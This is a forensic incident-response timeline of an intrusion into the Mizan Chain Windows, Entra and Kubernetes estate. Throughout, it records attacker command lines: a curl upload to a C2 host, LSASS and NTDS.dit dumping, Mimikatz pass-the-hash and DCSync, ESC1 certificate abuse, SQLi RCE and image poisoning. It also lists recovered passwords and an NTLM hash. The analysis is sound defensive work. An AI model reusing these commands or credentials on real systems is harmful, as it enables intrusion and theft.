# Master Incident Timeline — AIR-DS-2026-001 (ARTEX / Mizan Chain)

All times **UTC**. Sources are `ELK Logs/ELASTIC-LIVE-20261207/events/<file>.ndjson` (abbreviated `<stream>`), incident-window slices `derived/window/<stream>.window.jsonl`, and derived evidence in `investigation/evidence/`. "ID" is the Elasticsearch `_id` where captured; `L` is the source line number.

Attack window (per sibling `Azure Logs/README.md`): **2026-12-06T18:46Z → 2026-12-07T00:05Z**.

Rows marked **[RC]** are Azure Run Command script bodies recovered from `logs-windows.powershell_operational` event 4104 (`scriptNN.ps1`, executed as `MIZAN\SYSTEM` by the `MizanPay-Deploy` SP); **[MDE]** are Microsoft Defender for Endpoint detections (`logs-microsoft_defender_endpoint.log`; event time from `event.created`/`process.start`).

> **v1.1 reconciliation addendum.** The rows below are the v1.0 timeline and are **preserved
> unchanged**. The additional phase appended rows **T-086…T-106** (network / memory / disk / correlation);
> see **`IR_Report.md` v1.1 §6.1** and the per-plane timelines under `network_forensics/`,
> `memory_forensics/`, `disk_forensics/`, `correlation/`. Memory/disk rows are collection-timed
> (2026-12-07) where noted, distinct from occurrence times.

| Time (UTC) | Host / Entity | Event | Source / ref |
|---|---|---|---|
| 12-04 23:49:09 | dc01 | **Provisioning baseline:** RunCommand `Script_mzc-ad-populate_0.ps1` `New-ADUser` **`Helpdesk Temp`** (`OU=Staff,OU=MizanChain`) — `PasswordNeverExpires`, `ChangePasswordAtLogon=False` | `logs-mizan_dc.powershell_classic`; `evidence/helpdesk_temp_origin.txt` |
| 12-05 00:11:00 | dc01 | `Set-ADUser` writes password **cleartext** to AD `Description` (`Contractor onboarding - temp pwd Spring2026# (change after first login)`) | `logs-mizan_dc.powershell_classic` L53538/L54614 |
| 12-06 17:28:58 | Entra | `azure.provisioning` syncs the cleartext `Description` attribute to Entra | `logs-azure.provisioning` `_id AaJMadS-1sivRz9QtOEs` |
| 12-06 **18:00:13** **[RC]** | dc01/fs01/web01 | **`script3.ps1`** `curl POST … -F file=@C:\Temp\artex_stage\probe.txt https://artex.agenticir.si/api/workspace/upload?path=tasks/13/i172/exfil` — **first attacker RunCommand; explicit C2 upload channel** | `logs-windows.powershell_operational` 4104; `evidence/runcommand_scripts.jsonl` |
| 12-06 18:01–18:08 **[RC]** | dc01/fs01/web01 | **`script4–12.ps1`** AD Connect/SCIM recon: `TrustSettings.xml`, provisioning-agent trace logs, `Microsoft.SCIM.Provisioning.Setup.msi`, MSI-table dump | `evidence/runcommand_playbook.txt` |
| 12-06 18:09:15 | FS01$/CA01$/WEB01$ | Machine-account PKINIT logons (boot baseline) | `logs-system.security` 4768 PreAuthType 16 |
| 12-06 18:09:57 | ws01 | ws01 boot (baseline) | `logs-system.security` 6005 |
| 12-06 18:10:xx | ws01–ws07 | User logons (`r.cruz`, `a.berg`, …) — baseline | `logs-system.security` 4648 |
| 12-06 18:12 **[RC]** | all 8 hosts | **`script29/30.ps1`** LDAP `DirectorySearcher` dump (users+computers, incl. `description`,`info`,`ms-Mcs-AdmPwd`) — this reads `helpdesk.temp`'s cleartext password | `evidence/runcommand_playbook.txt`, `evidence/runcommand_decoded_payloads.txt` |
| 12-06 18:15:15 | web01$ | `adm.r.cruz` local logon (4648) | `evidence/security_4648_explicit.jsonl` |
| 12-06 18:27 **[RC]** | dc01/fs01/web01 | **`script14.ps1`** base64-decodes `pth.bat` pass-the-hash test → writes marker `\\dc01\C$\Windows\Temp\artex_da_marker.txt` | `evidence/runcommand_decoded_payloads.txt` |
| 12-06 18:30:12 | lnx01 (10.10.1.30) | KYC upload `t.aspx` customer `CUS-100007`, `curl/8.5.0` → **rejected** (pre-cursor probe) | `logs-mizanpay.upload` |
| 12-06 **18:46** | — | Attack window opens (documented scope) | `Azure Logs/README.md` |
| 12-06 19:03:19–19:21:26 | AppGW ← 37.27.52.19 | **84,668 requests to `/admin/Default.aspx`** (HTTP 200) — admin path brute-force | `logs-azure.application_gateway`, `derived/appgw_attacker_uris.txt` |
| 12-06 19:13:33–19:26:49 | AppGW/API ← 37.27.52.19 | SQLi via `/Track.aspx?ref=` → `UNION SELECT … FROM artex_out` (i144_out) | `logs-azure.application_gateway`, `logs-mizanpay.api` |
| 12-06 **19:13:03** | lnx01 (postgres) | Port-scan `10.10.3.1–11:10250` (kubelet), 508 `nc` checks | `logs-auditd.log`, `evidence/lnx01_k8s_pivot.txt` |
| 12-06 **19:14:17–19:14:20** | lnx01 (postgres) | `find /opt/mizan-deploy /opt/mizan-it /srv/mizan-ops`; `cat /opt/mizan-deploy/deploy.sh`; **`cat /opt/mizan-deploy/kubeconfig`** | `logs-auditd.log` L2250626 |
| 12-06 **19:14:25–19:14:45** | lnx01 (postgres) → k8s02:10250 | Kubelet `/run` exec into pods: `kyc/kyc-docs-…?cmd=id`; `payments/settlement-engine-…/settle?cmd=id; ls -la /keys`; `payments/mizanpay-api-…?cmd=id`/`cmd=env` | `logs-auditd.log`, `evidence/lnx01_k8s_pivot.txt` |
| 12-06 **19:15:34 / 19:15:52 / 19:17:24** | lnx01 (postgres) → k8s02:10250 | `cat /var/run/secrets/kubernetes.io/serviceaccount/token` from `mizanpay-api` and `kyc-docs` pods (**SA token theft**) | `logs-auditd.log` |
| 12-06 19:14:58–19:20:02 | lnx01 → k8s01/02 | **`payments/deployer` SA** reads payments secrets (`kubectl/v1.37.3`, from 10.10.1.30): `settlement-ad`, `mizanpay-db`, `fx-rates-provider`, `merchant-acquiring`, `payment-providers`, `payout-partners`, `mizanpay-api-keys`, `settlement-bank`; **`deployer-token` at 19:18:59.550**; cross-ns lists (kube-system/kyc/default/argocd/… → 403) | `logs-k8s.audit` |
| 12-06 19:25:47 / 20:15:01 | lnx01 (postgres) → k8s02:10250 | `settlement-engine` pod `cmd=sh -c cat /keys/*; echo ===ENV; env` — reads mounted **`settlement-ad`** key material | `logs-auditd.log` |
| 12-06 19:16:12 / 19:25:53 | k8s | `payments/mizanpay-api` SA reads secrets via `curl/8.5.0` / `Python-urllib/3.12` → **403** | `logs-k8s.audit` |
| 12-06 19:22:41–19:26:43 | dc01$ | `svc_settle` local explicit logons (4648) — LDAP bind phase | `evidence/security_4648_explicit.jsonl` |
| 12-06 19:22:59 **[MDE]** | lnx01 (postgres) | MDE *Suspicious process executed by a network service* — `sh -c 'base64 -d /tmp/ld.b64 > /tmp/ld.py; echo OK'` (T1190/T1505.003) | `logs-microsoft_defender_endpoint.log` |
| 12-06 19:24:17 / 19:24:24 | lnx01 (postgres) → dc01:636 | `python3 /tmp/ld.py 10.10.1.10:636 …` LDAP dump; then Postgres `COPY … FROM PROGRAM` LDAP bind **`MIZAN\helpdesk.temp` / `Spring2026#`** (creds harvested from the AD `Description` attribute — see F11#1) | `logs-auditd.log`; `logs-iis.access`; `logs-mizanpay.api` |
| 12-06 19:33:12 | Entra | `Add service principal` `O365 LinkedIn Connection` by Microsoft Graph (likely benign) | `logs-azure.auditlogs` |
| 12-06 19:39:35–19:40:39 | web01 (MizanPay) | `svc_settle` used to `dc01`, `fs01`, `ca01` (4648) — LDAP/WSMan pivot | `evidence/security_4648_explicit.jsonl` |
| 12-06 **19:40:30** | web01 (IIS APPPOOL\MizanPay) | **`findstr /s /i /m "MizanPay-Deploy" C:\inetpub\*.config … C:\AzureData\* …`** — discovery of the Azure SP credential (parent `w3wp.exe`) | `logs-system.security` L1146516/L1146518; `logs-windows.sysmon_operational` eid 1 (PID 5364) |
| 12-06 19:40:56 | web01 (MizanPay) | `cmd /c whoami /groups & net localgroup Administrators & dir C:\Temp & where mimikatz.exe` | `evidence/sysmon_attacker_procs.jsonl` |
| 12-06 19:41:06 | web01 (MizanPay) | `net use \\web01\C$ /user:MIZAN\svc_settle o3WJkSxBUQ1O6GA1G2HRBO7SAa1!` | `evidence/sysmon_attacker_procs.jsonl` |
| 12-06 19:41:09 | web01 (MizanPay) | `rundll32 comsvcs.dll, MiniDump 960 C:\Temp\l.dmp full` (LSASS dump attempt) | `evidence/sysmon_attacker_procs.jsonl` |
| 12-06 19:41–20:37 **[MDE]** | web01 | MDE names privilege-escalation tooling never alert-named by the 16 lab rules: **GodPotato** (`gp.exe -cmd "cmd /c whoami > C:\Windows\Temp\o1.txt"`), **JuicyPotato** (`jp.exe -l 11111 -t * …`), **EfsPotato**, **SpoofPrnt** (`ps.exe`); plus *Possible ongoing hands-on-keyboard activity (Cobalt Strike)* (`jp.jpg`) | `logs-microsoft_defender_endpoint.log`; `evidence/mde_highlights.txt` |
| 12-06 **19:42:02** | MizanPay-Deploy SP | First ARM sign-in (SP) | `logs-azure.signinlogs` |
| 12-06 **19:43:33** | WEB01 | **First `RUNCOMMAND/ACTION`** by `MizanPay-Deploy` SP from `135.116.68.125` | `logs-azure.activitylogs` |
| 12-06 ~19:43 **[MDE]** | web01/dc01/ca01 | MDE *Azure RunScript used to deploy malicious code* (`powershell -ExecutionPolicy Unrestricted -File script36.ps1`) + *Suspicious RunCommandExtension.exe behavior detected* | `logs-microsoft_defender_endpoint.log` |
| 12-06 19:47:05.208 / 19:50:51.360 | dc01 | **DCSync** — 4662 replication (Get-Changes) as `svc_settle` (MizanPay origin) | `evidence/security_4662_replication.jsonl` L2559254/L2557876 |
| 12-06 19:48:38.352 | dc01 | 4662 replication as `WEB01$` | `evidence/security_4662_replication.jsonl` L2558890 |
| 12-06 19:51:33 / 19:53:26 / 20:16:28 | web01 | Uploads `srv.ASHX`, `srv2.ASHX`, `f.ASHX` (`sha256 c9c51c0e…`) **accepted** | `logs-mizanpay.upload` |
| 12-06 19:53–20:29 | lnx01 → C2 | Contacts `artex.agenticir.si` (=37.27.52.19) | `logs-mizan_egress.proxy` |
| 12-06 20:01–20:02 | k8s02 (10.10.3.11) → C2 | Contacts `artex.agenticir.si` | `logs-mizan_egress.proxy` |
| 12-06 20:11–20:29 | web01 → C2 | Contacts `artex.agenticir.si` | `logs-mizan_egress.proxy` |
| 12-06 20:09–20:11 **[RC]** | fs01, web01 | **`script95/98/99.ps1`** stage `C:\CorpData\{Finance,HR,IT,Projects,Treasury}`, `mizan-core-etcd-2026-12-04.db`, `Finance_YearEnd_FY2025.zip`, `crm_full_export_2026-10-31.csv`, `ProgramData\MizanChain\records\*` → `C:\Temp\artex_stage`; read `mizanpay-config-backup-20251205.zip` | `evidence/runcommand_decoded_payloads.txt` |
| 12-06 20:11:54 **[RC]** | fs01, web01 | **`script0–2.ps1`** loopback SMB enumeration `\\127.0.0.1\{IT,HR,Projects}` as `svc_settle` | `evidence/runcommand_playbook.txt` |
| 12-06 **20:25:01–20:25:15** | dc01 (SYSTEM, `script19.ps1`) | `reg save hklm\{sam,security,system} C:\Temp\artx\*`; `comsvcs.dll MiniDump` → `C:\Temp\artx\lsass.dmp` (181,334,899 B); `ntdsutil ac i ntds ifm create full C:\Temp\artx\ifm`; `net share artx=C:\Temp\artx /grant:Everyone,READ` | `evidence/ps_attacker_scripts.jsonl`, `evidence/sysmon_attacker_procs.jsonl` |
| 12-06 20:25 **[MDE]** | dc01 | MDE *Suspicious credential dump from NTDS.dit* + *Ntdsutil collecting Active Directory information* + *Suspicious access to LSASS service* (`rundll32 comsvcs.dll MiniDump`) + *Indication of local security authority secrets theft* (`reg query HKLM\SECURITY\Policy\Secrets`) — **detected, not blocked** | `logs-microsoft_defender_endpoint.log` |
| 12-06 20:28:05 | ws01 | Scheduled task `\IT\Patch Saturday reminder` (user `r.cruz`) | `evidence/security_4697_4698_services.jsonl` |
| 12-06 20:31:54–20:33:04 | lnx01 → k8s | `payments/deployer` SA re-reads all payments secrets (`curl/8.5.0`) | `logs-k8s.audit` |
| 12-06 **20:33:29** | ca01 | **ADCS ESC1** 4886/4887 template `MizanVPNUser` requester `svc_settle` → `CN=adm.r.cruz`, serial `2a00000009f29a0f…` | `evidence/security_adcs_4886_4887_4888.jsonl` |
| 12-06 20:33:34 | dc01 | `icacls C:\Temp\artx /grant Everyone:(OI)(CI)(RX)` | `evidence/sysmon_attacker_procs.jsonl` |
| 12-06 **20:34:04** | dc01 → web01 | Web shell `f.ASHX?p=\\10.10.1.10\artx\ifm\Active Directory\ntds.dit` → HTTP 200, **100,663,523 bytes** (NTDS.dit exfil) | `logs-iis.access`, `evidence/iis_webshell.jsonl` |
| 12-06 20:35:59–20:37:16 | web01 (SYSTEM, `script14/15`) | `mk.exe sekurlsa::pth /user:adm.r.cruz /ntlm:05ad5572f1535cffdc945c9d399e73b6 /run:pth.bat`; `pth.bat` writes marker to `\\dc01\C$\Windows\Temp\artex_da_marker.txt`, `sc \\dc01 query`, `reg query \\dc01\…` | `evidence/ps_attacker_scripts.jsonl` |
| 12-06 20:53:08 / 20:53:12 | web01 upload | `pp.exe` **rejected**; `pp.jpg` (same `sha256 441cb057…`) **accepted** → `/uploads/kyc/CUS-777777/pp.jpg` (extension-filter bypass) | `logs-mizanpay.upload` |
| 12-06 **20:53:57–21:04:03** | dc01 (SYSTEM) | `Certify.exe request --template MizanVPNUser --subject CN=adm.r.cruz`; `Rubeus asktgt … /certificate:ad4.pfx`; `mk.exe lsadump::dcsync /user:krbtgt` | `evidence/sysmon_attacker_procs.jsonl` |
| 12-06 20:53:58 / 21:00:53 / 21:02:28 | ca01 | ADCS ESC1 4886/4887 (serials `…0ac2cabb…`, `…0be736c6…`, and `CN=Renzon Cruz (admin)` SAN `adm.r.cruz@mizanchain.com`, `…0c01842f…`) | `evidence/security_adcs_4886_4887_4888.jsonl` |
| 12-06 20:55:45 / 20:56:29 | dc01 | 4662 full replication set as `dc01$` (on-host `lsadump::dcsync`) | `evidence/security_4662_replication.jsonl` L2361770-2361792 |
| 12-06 20:59:36 | Entra ← 37.27.52.19 | `helpdesk.temp@mizanchain.com` sign-in **success** (`curl/7.88.1`) | `logs-azure.signinlogs` |
| 12-06 20:59:48 | Entra | `helpdesk.temp` creates app **`pentest-i200-test`** (appId `89be0609-…`) + owner + SP | `logs-azure.auditlogs`, `evidence/entra_audit_attacker.txt` |
| 12-06 **21:01:03** | ws01 (SYSTEM, `script74`) | `curl -o C:\artx\pp.jpg http://10.10.1.20/uploads/kyc/CUS-777777/pp.jpg` | `evidence/ps_attacker_scripts.jsonl` |
| 12-06 **21:03:01.867** | dc01 ← 10.10.1.10 | **PKINIT** TGT for `adm.r.cruz` (4768 PreAuthType 16) via ESC1 cert | `evidence/security_kerberos_pkinit.jsonl` |
| 12-06 21:09:10–21:10:27 | ca01 | `Rubeus ptt /ticket:adm.kirbi`; `mk.exe lsadump::dcsync krbtgt`; `Rubeus asktgs /service:cifs/dc01` | `evidence/sysmon_attacker_procs.jsonl` |
| 12-06 21:02–21:18 **[RC]** | ws03, ws04, ws05, ws06, ws07 | **`script33–46.ps1`** browser/DPAPI credential theft: `Edge\User Data\{Login Data,Cookies,Web Data}`, `Microsoft\Protect`, `Microsoft\Credentials`, `UsrClass.dat`, `Vault` → `C:\Temp\loot\<ws>`/`C:\Temp\push*` renamed `i230_<ws>__…`, uploaded via `put.ASHX` (see F14) | `evidence/runcommand_decoded_payloads.txt`; `logs-microsoft_defender_endpoint.log` |
| 12-06 21:16:20 | ws01 | Scheduled task `\IT\Disk space report` | `evidence/security_4697_4698_services.jsonl` |
| 12-06 21:23–21:25 | AppGW/API ← 37.27.52.19 | SQLi `DELETE FROM artex_out` + `UNION SELECT string_agg(line…)` (OS command output retrieval) | `logs-azure.application_gateway`, `logs-mizanpay.api` |
| 12-06 21:25:37 | lnx01 → k8s | `payments/deployer` SA reads `mizanpay-api-keys` (`Python-urllib/3.12`) | `logs-k8s.audit` |
| 12-06 22:01–22:14 | ws02 (SYSTEM, `script58–69`) | `Add-MpPreference` exclusions; `mk/mk2/mkx.exe sekurlsa::logonpasswords|cloudap|tickets`, `lsadump::cache` → `C:\Temp\loot\ws02\mimi\*.txt` (many "Access is denied" — AV blocked) | `evidence/ps_attacker_scripts.jsonl` |
| 12-06 23:00:19 | Entra | `adm.r.cruz` (135.116.68.125) `Add member to role` | `logs-azure.auditlogs` |
| 12-06 **23:01:36** | Entra | `Add member to role outside of PIM (permanent)` → **`Helpdesk Temp` added to Global Administrator** | `logs-azure.auditlogs` |
| 12-06 23:01:05–23:01:33 | fs01 (SYSTEM, `script38/39`) | Enumerate Entra apps (`pentest-i200-test`, `SecOps SIEM Connector`, `SIM-Vendor Cloud Backup Connector`, …) | `evidence/ps_attacker_scripts.jsonl` |
| 12-06 23:02:42 | ws01 | Scheduled task `\IT\GPO report` | `evidence/security_4697_4698_services.jsonl` |
| 12-06 23:14:00–23:16 | ws02 | `esentutl /y /vss …\config\SAM /d SAM\SAM.hiv` (via `wmiprvse`) | `evidence/ps_attacker_scripts.jsonl` |
| 12-06 23:14 **[MDE]** | ws02 | MDE *Credential Dumping Via Esentutl* + *Reading files from volume shadow copies* (SAM/SYSTEM) + *Sensitive info theft via Security Account Manager*; browser-store theft on ws02/ws03 triggers *Possible theft of passwords and other sensitive web browser information* | `logs-microsoft_defender_endpoint.log`; `evidence/mde_highlights.txt` |
| 12-06 23:15:28 / 23:18:27 / 23:19:22 | ws04 | `net use R: \\10.10.1.10\artx /user:svc_settle …`; `… /user:adm.r.cruz Pz9!mZan#2026x`; `sc \\10.10.1.10 query NTDS` | `evidence/security_4648_explicit.jsonl`, `evidence/sysmon_attacker_procs.jsonl` |
| 12-06 **23:22:58** | Entra | `Add member to role outside of PIM (permanent)` → **`Renzon Cruz (admin)` (`281e5e83-…`) added to Global Administrator** | `logs-azure.auditlogs` |
| 12-06 23:22:02 / **23:24:43** | Entra | Update `SIM-Vendor Cloud Backup Connector`; add credential (`DisplayName=pentest-i251`) | `logs-azure.auditlogs`, `evidence/entra_audit_attacker.txt` |
| 12-06 23:31–23:38 | AppGW/API ← 37.27.52.19 | SQLi `CREATE TABLE artex_out_252 … COPY … FROM PROGRAM 'sh /tmp/pl.sh'` (repeat PostgreSQL RCE) | `logs-azure.application_gateway`, `logs-mizanpay.api` |
| 12-06 23:32:25–23:38:33 | lnx01 → k8s | `payments/deployer` SA creates/deletes pod **`pentest-hijack-check`** (`curl/8.5.0`) | `logs-k8s.audit` |
| 12-06 23:54:47–00:00:12 | k8s | **`k.haddad`** reads `infra/backup-objstore`, `kyc/kyc-screening-providers`, `kube-system/k8s02.node-password.k3s` | `logs-k8s.audit` |
| 12-06 23:54:09 / 00:01:04 | dc01 | `svc_deploy` explicit-credential logons (4648) | `evidence/security_4648_explicit.jsonl` |
| 12-06 23:59:14–23:59:17 | lnx01 | `base64 -w0 sec/<ns>__<secret>.txt` then `cat sec/*.b64` — **collection of all dumped k8s secrets** (incl. `payments__deployer-token`, `payments__mizanpay-api-keys`, `kube-system__k8s02.node-password.k3s`) | `logs-auditd.log` L217474/L217546/L217582 |
| 12-07 00:01:02 | web01 (SYSTEM, `script26`) | IMDS token request `169.254.169.254/metadata/identity/oauth2/token` (ARM+KeyVault); LDAPS bind `svc_deploy:D3ploy!2019` to `dc01:636` | `evidence/ps_attacker_scripts.jsonl` |
| 12-07 00:05:03 | MizanPay-Deploy SP | Last SP sign-in | `logs-azure.signinlogs` |
| 12-07 **00:05** | — | Attack window closes (documented scope) | `Azure Logs/README.md` |
| 12-07 01:17:18 | DC01 | Last `RUNCOMMAND/ACTION` failure (`VMExtensionProvisioningTimeout`) | `logs-azure.activitylogs` |
| 12-07 03:17–03:23 | ws02/ws03/ws06 | `velociraptor-client.agenticir.si` (31.97.59.174) collection transfers (post-incident IR, benign) | `logs-mizan_egress.proxy` |
| 12-07 15:48 | — | Dataset ends | `manifest.json` |

## Post-compromise credential material (recovered from telemetry)
`svc_settle` `o3WJkSxBUQ1O6GA1G2HRBO7SAa1!`; `adm.r.cruz` NTLM `05ad5572f1535cffdc945c9d399e73b6` + cleartext `Pz9!mZan#2026x`; `svc_deploy` `D3ploy!2019`; `helpdesk.temp` `Spring2026#`; PFX password `Pfx123!`; `krbtgt` (DCSync target).

## Exfiltration volume (edge-reconciled)
- **App Gateway** `sentBytes` = **187,528,687 B** vs **IIS** response body = **186,922,321 B** over **137,329** requests from `37.27.52.19` → **~179 MiB served to the attacker**.
- Dominant channel: **`/uploads/kyc/CUS-777777/f.ASHX` = 151 MB / 514 requests** (the `?p=` file-read command interface), plus `mk.exe` 4.07 MB, `Certify.exe` 996 KB, `Rubeus.exe` 474 KB, `backups/mizanpay_db_2026-11-30.sql` 218 KB, `/admin/Default.aspx` 22.5 MB. Largest single response: **NTDS.dit 100,663,523 B** (`f.ASHX?p=\\10.10.1.10\artx\ifm\Active Directory\ntds.dit`, 20:34:04).
- Ingress to attacker: AppGW `receivedBytes` 37,097,275 B vs IIS request body 27,109,541 B.
- The SOC egress proxy only saw the C2 **TLS handshake** (`artex.agenticir.si`=`37.27.52.19`, 37 flows, ~25 KB up / ~82 KB down, `mode=deny verdict=allow`) — payload was inside TLS. Refs: `evidence/appgw_bytes.txt`, `evidence/iis_attacker_bytes.txt`, `evidence/exfil_bytes_reconciliation.txt`.

## Detection summary (lab rules vs endpoint)
- **Lab ELK rules:** 965 alerts / 16 rules — named ADCS, PKINIT, DCSync-adjacent, egress, k8s secret access; **did not** name initial-access upload/web-shell, RunCommand abuse, or DB-RCE.
- **Microsoft Defender for Endpoint:** **239 unique window detections** (from ~145 k raw) — named *Azure RunScript used to deploy malicious code*, *Suspicious shell execution from database service*, *Possible web shell file and post-exploitation activity*, *Suspicious credential dump from NTDS.dit*, *Mimikatz/Kekeo/Ravartar/Rubeus*, the **potato** family (GodPotato/JuicyPotato/EfsPotato/SpoofPrnt), and browser/DPAPI theft.
- **Prevention: none.** Across the full MDE window `detectionStatus ∈ {Detected, None}`, `action = null` for every row, **no `Blocked`/`Quarantined`/`Remediated` status** (`evidence/mde_status_analysis.txt`). The actor achieved every objective. Refs: `evidence/mde_detections.jsonl`, `evidence/mde_detections.summary.txt`, `evidence/mde_highlights.txt`.

## Host-triage timeline (Phase 9 — on-disk corroboration)

Rows marked **[HOST]** are recovered from the per-host endpoint triage (`Forensics Triage/extracted/`): Prefetch (`evidence/prefetch_tools.txt`), Amcache (`evidence/windows_amcache.txt`), MFT/USN (`evidence/windows_file_timeline.txt`, `evidence/windows_attacker_paths.txt`), ca01 Security `.evtx` (`evidence/ca01_cert_events.txt`), dc01 Defender MPLog (`evidence/dc01_defender_mplog.txt`).

| Time (UTC) | Host / Entity | Event | Source / ref |
|---|---|---|---|
| 12-05 12:49:30 | ca01 | **[HOST]** Provisioning: `mzcadmin` (SID …-500) creates CA key `MizanChain-Root-CA`; `Script_mzc-ad-adcs_0.ps1` (RunCommandHandler) creates the CA/template | `evidence/ca01_cert_events.txt` (5058/5061) |
| 12-05 13:06 | ca01 | **[HOST]** `mzcadmin` CA operations + local-admin creation (4738/4732/4627 type 8) | `evidence/ca01_cert_events.txt` |
| 12-06 19:59:52 | web01 | **[HOST]** Amcache records **`mk.exe` sha1 `e3b6ea8c46fa831cec6f235a5cf48b38a4ae8d69`** executed (web-shell drop dir) | `evidence/windows_amcache.txt` |
| 12-06 20:11:08–20:16:49 | web01 | **[HOST]** `C:\Temp\artex_stage\` created (198 files: `CorpData\*`, `Records\*`) — corporate-data staging | `evidence/windows_attacker_paths.txt` |
| 12-06 **20:25:01–20:25:17** | dc01 | **[HOST]** `C:\Temp\artx\` (84 files) + Prefetch **`NTDSUTIL` 20:25:02** — NTDS.dit/IFM staging (matches the 20:34 `ntds.dit` exfil) | `evidence/windows_attacker_paths.txt`, `evidence/prefetch_tools.txt` |
| 12-06 20:32 / 20:37 / 20:38 | web01 | **[HOST]** Prefetch last-run `RUBEUS` 20:32, `MK` 20:37, `CERTIFY` 20:38 | `evidence/prefetch_tools.txt` |
| 12-06 20:33:29 | ca01 ← web01 | **[HOST]** ESC1 cert **RequestId=9**: `MIZAN\svc_settle` requests `MizanVPNUser` cert `CN=adm.r.cruz` via **`Certify.exe`** from web01; serial `…0009` | `evidence/ca01_cert_events.txt` (4886/4887) |
| 12-06 20:53:58 / 21:00:53 | ca01 ← dc01 | **[HOST]** ESC1 certs RequestId=10/11 via `Certify.exe` from dc01 (serials `…000a`/`…000b`) | `evidence/ca01_cert_events.txt` |
| 12-06 20:54:56–20:57:01 | dc01 | **[HOST]** `C:\Windows\Temp\artex_esc1_marker{,2}.txt` created (operator success markers) | `evidence/windows_attacker_paths.txt` |
| 12-06 **20:57:09–21:00:59** | dc01 | **[HOST]** Defender MPLog SDN queries for `C:\Temp\{Rubeus.exe,mk.exe,Certify.exe}`; `mk.exe` classified **`HackTool:Win32/Mimikatz!pz`** — **detected, not blocked** (ASR `Action: AUDIT`) | `evidence/dc01_defender_mplog.txt` |
| 12-06 21:02 / 21:04 | dc01 | **[HOST]** Prefetch `CERTIFY` 21:02, `MK.EXE`/`RUBEUS` 21:04 | `evidence/prefetch_tools.txt` |
| 12-06 21:02:28 | ca01 ← dc01 | **[HOST]** ESC1 cert RequestId=12: `CN=Renzon Cruz (admin)`, SAN `adm.r.cruz@mizanchain.com` via `Certify.exe`; serial `…000c` | `evidence/ca01_cert_events.txt` |
| 12-06 21:09:10 | ca01 | **[HOST]** `C:\Temp\adm.kirbi` created — **Kerberos ticket extracted after ESC1/PKINIT** | `evidence/windows_attacker_paths.txt` |
| 12-06 21:09:10 | ca01 | **[HOST]** `C:\Temp\Rubeus.exe ptt /ticket:C:\Temp\adm.kirbi` — inject ESC1-forged PKINIT ticket | `evidence/ca01_host_process_events.txt` (4688) |
| 12-06 **21:09:11** | ca01 | **[HOST]** `C:\Temp\mk.exe privilege::debug "lsadump::dcsync … /user:krbtgt /authticket:C:\Temp\adm.kirbi"` — **DCSync of `krbtgt` (Golden-Ticket material)** | `evidence/ca01_host_process_events.txt` (4688) |
| 12-06 21:09:53 / 21:10:27 | ca01 | **[HOST]** `Rubeus asktgs /service:cifs/dc01… /enctype:aes256 /ptt` (request/inject CIFS ticket) | `evidence/ca01_host_process_events.txt` |
| 12-06 23:09:36–23:10:51 | ca01 | **[HOST]** four `net.exe use` mounts of `\\dc01\SYSVOL` and `\\10.10.1.15\Treasury` with **cleartext `svc_settle` creds** (drives `Z:`/`Y:`) | `evidence/ca01_host_process_events.txt` |
| 12-05 06:57:46 | fs01 | **[HOST]** `icacls C:\CorpData\Treasury\Settlements /grant MIZAN\svc_settle:(OI)(CI)M` — `svc_settle` granted Modify on the settlement share (provisioning; explains the actor's later access) | `evidence/windows_evtx_attacker.txt` (4688) |
| 12-06 **20:29:23** | lnx01 | **[HOST]** C2 fetch response captured: `HTTP/1.1 308 Permanent Redirect` → `location: https://37.27.52.19/lib.tgz` (`server: Caddy`) — exact corroboration of the egress01 `GET /lib.tgz` | `evidence/lnx01_c2_download_and_stragglers.txt` (`artex/h`) |
| 12-06 20:15:01 | lnx01 → fs01 | **[HOST]** settlement-engine pod log: `batch_written SETTLE-20261206-2015` to `\\fs01.corp.mizanchain.com\Treasury\Settlements`; `bank_upload_skipped` (UAT) | `evidence/lnx01_c2_download_and_stragglers.txt` |
| 12-06 23:34–23:38 | lnx01 | **[HOST]** rogue image layer `hj/app/settle.py` (457 B) built — `print("HIJACK-MARKER-v2")` + base64 dump of `/keys/*`, env, and SA token (replaces the original `img/app/settle.py` settlement engine) | `evidence/lnx01_c2_download_and_stragglers.txt` |
| 12-06 **23:34/23:36/23:38** | lnx01 → registry | **[HOST]** three `PUT /v2/mizan/settlement-engine/manifests/1.4.0` pushes append `COPY app/settle.py # hijack layer (pentest)` layers to the **production payments image** `registry.corp.mizanchain.com:30500/mizan/settlement-engine:1.4.0` | `evidence/lnx01_attacker_workspace.txt` (manifest history) |
| 12-06 23:32–23:38 | k8s01 | **[HOST]** probe pod `pentest-hijack-check` (poisoned image, `settlement-bank` mounted at `/keys`) created to verify the hijack | `evidence/lnx01_attacker_workspace.txt` |
| 12-07 04:15/05:15/06:15 | k8s02 | **[HOST]** `settlement-engine` pod re-executes poisoned `settle.py` hourly: `HIJACK-MARKER-v2` + `KEY bank_sftp_ed25519`/`payment_signing.pem` + `ENV` + `TOKEN` | `evidence/k8s_egress_triage.txt` |
| 12-06 23:43 | fs01 | **[HOST]** `net.exe use \\10.10.1.15\{Finance,HR,IT,Projects}` with cleartext `svc_settle` creds (share sweep) | `evidence/fs01_sysmon_attacker_commands.txt` |
| 12-06 23:50–23:53 | fs01 → k8s | **[HOST]** `certutil -MergePFX` builds `cl.pfx`; `curl --cert cl.pfx -k https://k8s.corp.mizanchain.com:6443/...` incl. **`/api/v1/namespaces/kyc/secrets`** — k8s API pivot from fs01 | `evidence/fs01_sysmon_attacker_commands.txt` |
| 12-06 23:55 | fs01 | **[HOST]** loot staged: `C:\Temp\i267\loot\{fy2025.zip,hr_oct.zip,DecemberClose,k8s runbooks}` (Sysmon EID 11) | `evidence/fs01_sysmon_attacker_commands.txt` |
| 12-06 **23:57:58** | fs01 | **[HOST]** **`cloudadmin@mizanchain.onmicrosoft.com` ROPC credential theft** — `curl -X POST … grant_type=password&username=cloudadmin…&password=Welcome1!` → `C:\Temp\i267\ropc.json` | `evidence/fs01_sysmon_attacker_commands.txt` |
| 12-06 22:48:41–22:52:31 | ws01 | **[HOST]** `C:\Temp\push\` (3,286 files, `i237_ws01__*` browser-profile push) | `evidence/windows_attacker_paths.txt` |
| 12-06 22:51–22:52 | ws04–ws07 | **[HOST]** `C:\Temp\push2\` (139–252 files, `i230_*`) | `evidence/windows_attacker_paths.txt` |
| 12-06 **23:47:28–23:58:00** | fs01 | **[HOST]** `C:\Temp\i267\` (1,517 files incl. `ropc.json`) — loot staging | `evidence/windows_attacker_paths.txt` |
| 12-06 23:51 | fs01 | **[HOST]** Prefetch `CERTUTIL` last-run | `evidence/prefetch_tools.txt` |
